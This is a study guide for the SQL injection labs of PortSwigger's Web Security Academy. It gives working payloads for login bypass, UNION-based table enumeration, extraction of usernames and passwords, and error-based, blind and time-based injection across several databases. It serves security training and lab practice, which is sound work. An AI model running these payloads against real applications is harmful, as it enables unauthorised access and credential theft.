# SQL Injection – PortSwigger Solutions & Payload Reference

## 1. Where to Test

SQL Injection occurs when an application inserts user-controlled input into an SQL query without properly handling it.

Look for parameters that interact with database records.

### Common Parameters to Test

| Parameter | Example |
|---|---|
| `id` | `?id=10` |
| `category` | `?category=Gifts` |
| `username` | `username=administrator` |
| `email` | `email=user@example.com` |
| `search` | `?search=phone` |
| `productId` | `?productId=15` |
| `filter` | `?filter=available` |
| `sort` | `?sort=price` |
| `order` | `?order=ascending` |

### Common Places to Inspect

1. Login forms.
2. Product categories.
3. Product search functionality.
4. User profile pages.
5. Product details.
6. Filtering and sorting functionality.
7. URL parameters.
8. POST request parameters.
9. JSON request properties.
10. Cookie values used in database queries.

**Burp Suite Tip:** Inspect GET parameters, POST parameters, cookies, and JSON properties.

---

## 2. Basic SQL Injection Concepts

### A. SQL Injection Testing

Start by checking how the application handles special characters.

**Characters to test:**

```text
'
"
/
```

**Explanation:**
- `'` tests whether the application uses single-quoted SQL strings.
- `"` tests double-quoted contexts.
- `/` can help identify unusual input handling, but is not itself a standard SQL injection character.

Look for:
- SQL error messages.
- Unexpected application responses.
- Changes in returned records.
- HTTP status code changes.

### B. String Comparison

**Payload:**

```sql
' OR '1'='1
```

**Explanation:**
- `'1'='1` is always TRUE.
- `OR` allows the condition to succeed even if the original condition is false.
- Depending on the original query, this can change which records are returned.

### C. SQL Comments

Comments can cause the database to ignore the remaining part of a query.

| Syntax | Database |
|---|---|
| `--` | Most major SQL databases |
| `#` | MySQL / MariaDB |
| `/* */` | Most major SQL databases |

**Common examples:**

```sql
--
-- -
--+
#
/*
```

**Important:** Some databases require whitespace after `--`. The exact behavior depends on the database and how the application decodes the request.

### D. Identifying the Number of Columns

Use `ORDER BY` to identify how many columns the original query returns.

**Example:**

```sql
' ORDER BY 5--
```

**Explanation:**
- `ORDER BY` sorts query results using a selected column.
- Increase the column number until the database returns an error.
- The highest valid number indicates the number of columns.

---

## 3. Apprentice – PortSwigger Solutions

### Lab 1: SQL Injection Vulnerability in WHERE Clause Allowing Retrieval of Hidden Data

**Technique:** Boolean condition manipulation.

**Parameter:** `category`

**Payload:**

```text
'+OR+1=1--
```

**Explanation:**
- The original query filters products by category.
- `OR 1=1` creates an always-true condition.
- The comment prevents the remaining query from interfering.

**Key takeaway:** A vulnerable WHERE clause can return records that were not supposed to be displayed.

### Lab 2: SQL Injection Vulnerability Allowing Login Bypass

**Technique:** SQL comment injection.

**Parameter:** `username`

**Payload:**

```text
administrator'--
```

**Explanation:**
- The application checks the supplied username and password.
- The single quote closes the username string.
- `--` comments out the remaining part of the query.
- In the lab's vulnerable query, this removes the password condition.

**Key takeaway:** SQL injection in authentication queries can allow unauthorized login.

---

## 4. Practitioner – UNION-Based SQL Injection

UNION-based SQL injection combines results from the original query with results from another SELECT query.

### Important Requirements

1. Both SELECT statements must return the same number of columns.
2. Corresponding columns must have compatible data types.
3. The application must display some of the returned data.

### Lab 3: Determining the Number of Columns

**Technique:** UNION-based SQLi.

**Parameter:** `category`

**Payloads:**

```sql
'+UNION+SELECT+NULL--
```

```sql
'+UNION+SELECT+NULL,NULL--
```

```sql
'+UNION+SELECT+NULL,NULL,NULL--
```

**Explanation:**
- Start with one `NULL`.
- Increase the number of columns.
- Continue until the query executes successfully.
- The successful number identifies the column count.

### Lab 4: Finding Columns That Accept Text

Once the column count is known, test which columns accept text.

**Example with two columns:**

```sql
'+UNION+SELECT+'abc','def'--
```

**Explanation:**
- Both columns contain text values.
- Observe which values appear in the response.
- This identifies which columns can display text.

**Additional test:**

```sql
'+UNION+SELECT+NULL,'abc'--
```

This checks whether the second column accepts and displays text.

### Lab 5: Retrieving Database Version

The version query depends on the database type.

#### Oracle

**Display text:**

```sql
'+UNION+SELECT+'abc','def'+FROM+dual--
```

**Retrieve version:**

```sql
'+UNION+SELECT+BANNER,+NULL+FROM+v$version--
```

**Important:**
- Oracle requires a `FROM` clause in ordinary SELECT statements.
- `DUAL` is Oracle's built-in dummy table.
- `v$version` contains database version information.

#### MySQL

**Display text:**

```sql
'+UNION+SELECT+'abc','def'#
```

**Retrieve version:**

```sql
'+UNION+SELECT+@@version,+NULL#
```

#### Microsoft SQL Server

The version can be retrieved using:

```sql
'+UNION+SELECT+@@version,+NULL--
```

**Note:** The exact comment syntax and URL encoding depend on the application's SQL context.

---

## 5. Database Enumeration

Database enumeration means discovering database tables and their columns.

### A. Non-Oracle Databases

Many databases support `information_schema`.

**List table names:**

```sql
'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--
```

**Explanation:**
- `information_schema.tables` contains information about database tables.
- `table_name` returns table names.

**Lab-specific credential table example:**

```sql
'+UNION+SELECT+username_abcdef,+password_abcdef+FROM+users_abcdef--
```

**Explanation:**
- `users_abcdef` is a lab-generated table name.
- `username_abcdef` and `password_abcdef` are example column names.
- PortSwigger generates different names in different labs.

### B. Oracle Database

Oracle uses different system views.

**List table names:**

```sql
'+UNION+SELECT+table_name,+NULL+FROM+all_tables--
```

**List column names:**

```sql
'+UNION+SELECT+column_name,+NULL+FROM+all_tab_columns+WHERE+table_name='USERS_ABCDEF'--
```

**Lab-specific credential table example:**

```sql
'+UNION+SELECT+USERNAME_ABCDEF,+PASSWORD_ABCDEF+FROM+USERS_ABCDEF--
```

**Explanation:**
- `all_tables` lists tables accessible to the current user.
- `all_tab_columns` provides column information.
- `table_name` identifies the table.
- `column_name` identifies its columns.

**Important:** Oracle stores unquoted object names in uppercase by default.

---

## 6. Combining Database Columns

Sometimes the application displays only one column, but the information you need is stored in two columns.

You can combine values into one result.

### Lab 6: Concatenating Username and Password

**Test the text column:**

```sql
'+UNION+SELECT+NULL,'abc'--
```

**Retrieve combined values:**

```sql
'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```

**Explanation:**
- `||` concatenates strings in Oracle and PostgreSQL.
- `username` contains the username.
- `password` contains the password.
- `~` separates the two values.

**Example result format:**

```text
administrator~example
```

**Important:** MySQL commonly uses `CONCAT()` instead of `||` for string concatenation, depending on its SQL mode.

---

## 7. Error-Based SQL Injection

Error-based SQLi uses database errors to reveal information.

### A. Type Conversion Errors

**Example payload:**

```sql
' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```

**Another example:**

```sql
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

**Explanation:**
- `CAST()` converts a value into another data type.
- The selected username or password is treated as an integer.
- If the value cannot be converted, the database may return an error containing information about the value.

**Database compatibility:**
- `LIMIT 1` is supported by PostgreSQL and MySQL.
- Microsoft SQL Server uses different row-limiting syntax.
- Oracle uses different row-limiting syntax.

---

## 8. Blind SQL Injection

Blind SQL injection occurs when the application does not display query results or useful SQL errors.

Instead, you identify the result through indirect behavior.

There are three important techniques:

1. Boolean-based SQLi.
2. Conditional error-based SQLi.
3. Time-based SQLi.

### A. Boolean-Based SQL Injection

**Test TRUE condition:**

```sql
' AND '1'='1
```

**Test FALSE condition:**

```sql
' AND '1'='2
```

**Explanation:**
- The first condition is TRUE.
- The second condition is FALSE.
- Compare the application responses.
- A consistent difference can indicate a blind SQL injection vulnerability.

### B. Extracting Password Length

**Example payload:**

```sql
xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>§N§)='a
```

**Explanation:**
- `LENGTH(password)` checks the password length.
- `§N§` is a Burp Intruder payload position.
- Increase the value of N.
- Observe when the application response changes.

### C. Extracting Individual Characters

**Example payload:**

```sql
xyz' AND (SELECT SUBSTRING(password,POS,1) FROM users WHERE username='administrator')='§a§'
```

**Explanation:**
- `SUBSTRING()` retrieves one character.
- `POS` represents the character position.
- `§a§` represents the character being tested.
- Different responses help identify the correct character.

**Important:** Function names and syntax can vary between database systems.

---

## 9. Oracle Blind SQL Injection

Oracle has different syntax for string concatenation and conditional expressions.

### A. Confirming the Injection

**Payload:**

```sql
xyz'||(SELECT '' FROM dual)||'
```

**Explanation:**
- `||` concatenates strings.
- `DUAL` is Oracle's dummy table.
- This tests whether the input is interpreted as part of an SQL expression.

### B. Checking Password Length

**Payload:**

```sql
xyz'||(SELECT CASE WHEN LENGTH(password)>N THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

**Explanation:**
- `CASE WHEN` evaluates a condition.
- `LENGTH(password)>N` checks password length.
- `TO_CHAR(1/0)` generates a database error.
- The error behavior can reveal whether the condition is TRUE.

### C. Checking Individual Characters

**Payload:**

```sql
xyz'||(SELECT CASE WHEN SUBSTR(password,POS,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

**Explanation:**
- `SUBSTR()` retrieves a character.
- `POS` represents its position.
- The comparison checks whether the character matches.
- The error response indicates whether the condition is TRUE.

---

## 10. Time-Based SQL Injection

Time-based SQLi uses a delay to determine whether a condition is TRUE.

### PostgreSQL

**Basic delay:**

```sql
'||pg_sleep(10)--
```

**Explanation:**
- `pg_sleep(10)` pauses PostgreSQL execution for approximately 10 seconds.
- A noticeable delay can indicate successful execution.

### A. Checking Password Length

**Example:**

```text
x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>§N§)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

**Explanation:**
- Checks whether the administrator's password is longer than N characters.
- If TRUE, PostgreSQL waits.
- If FALSE, it does not wait.
- Burp Intruder can automate testing different values.

### B. Checking Individual Characters

**Example:**

```text
x%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,POS,1)='§a§')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

**Explanation:**
- `SUBSTRING()` retrieves an individual character.
- The character is compared against a candidate.
- A delay indicates a matching character.
- Repeat for different positions.

---

## 11. Database-Specific Quick Reference

| Feature | Oracle | MySQL | PostgreSQL | Microsoft SQL Server |
|---|---|---|---|---|
| Dummy table | `DUAL` | Not required | Not required | Not required |
| Version | `v$version` | `@@version` | `version()` | `@@version` |
| Table metadata | `all_tables` | `information_schema.tables` | `information_schema.tables` | `information_schema.tables` |
| Column metadata | `all_tab_columns` | `information_schema.columns` | `information_schema.columns` | `information_schema.columns` |
| String concatenation | `||` | `CONCAT()` | `||` | `+` |
| Sleep function | No direct equivalent in this syntax | `SLEEP()` | `pg_sleep()` | `WAITFOR DELAY` |
| Character extraction | `SUBSTR()` | `SUBSTRING()` | `SUBSTRING()` | `SUBSTRING()` |

---

## 12. SQL Injection Testing Checklist

### Discovery
- [ ] Identify database-related parameters.
- [ ] Test single and double quotes.
- [ ] Observe SQL errors.
- [ ] Compare TRUE and FALSE conditions.
- [ ] Identify the database type.

### UNION-Based SQLi
- [ ] Determine the number of columns.
- [ ] Identify columns that accept text.
- [ ] Retrieve database version information.
- [ ] Identify database tables.
- [ ] Identify relevant column names.
- [ ] Understand how multiple values can be displayed.

### Blind SQLi
- [ ] Test Boolean-based conditions.
- [ ] Check conditional response differences.
- [ ] Understand password-length checks.
- [ ] Understand character-position checks.
- [ ] Learn database-specific time-delay functions.

### Documentation
- [ ] Record the vulnerable parameter.
- [ ] Record the database type.
- [ ] Save the successful lab payload.
- [ ] Record the expected and actual response.
- [ ] Document the vulnerability and remediation.

---

## 13. Common Mistakes

**1. Assuming every database uses the same syntax**

Oracle, MySQL, PostgreSQL, and Microsoft SQL Server have different functions and query syntax.

**2. Forgetting the column count**

UNION queries must return the same number of columns as the original query.

**3. Ignoring data types**

Matching column counts is not enough. Corresponding columns must also accept compatible data types.

**4. Confusing comments**

`--` and `#` are not interchangeable across every database.

**5. Assuming errors are required**

Blind SQL injection can work without displaying SQL errors.

**6. Confusing `||` with `OR`**

In Oracle and PostgreSQL, `||` concatenates strings. `OR` performs a logical operation.

**7. Forgetting URL encoding**

Burp Suite may display encoded values differently from how the application processes them.

---

## 14. Final Key Takeaways

| Technique | Main Purpose |
|---|---|
| Basic SQLi | Identify unsafe SQL input |
| Boolean-based SQLi | Change query conditions |
| Comment injection | Ignore remaining query content |
| ORDER BY | Identify column count |
| UNION SELECT | Combine query results |
| Database enumeration | Identify tables and columns |
| Version detection | Identify database software |
| Error-based SQLi | Learn information through errors |
| Blind SQLi | Infer information from response behavior |
| Time-based SQLi | Infer information using delays |
| String concatenation | Combine multiple values into one result |

**Main Lesson:** SQL Injection happens when user input is treated as part of an SQL command instead of being handled safely as data.

**Recommended Tools:**
- Burp Suite Repeater
- Burp Suite Intruder
- Burp Suite Decoder
- CyberFox Browser
- PortSwigger Web Security Academy
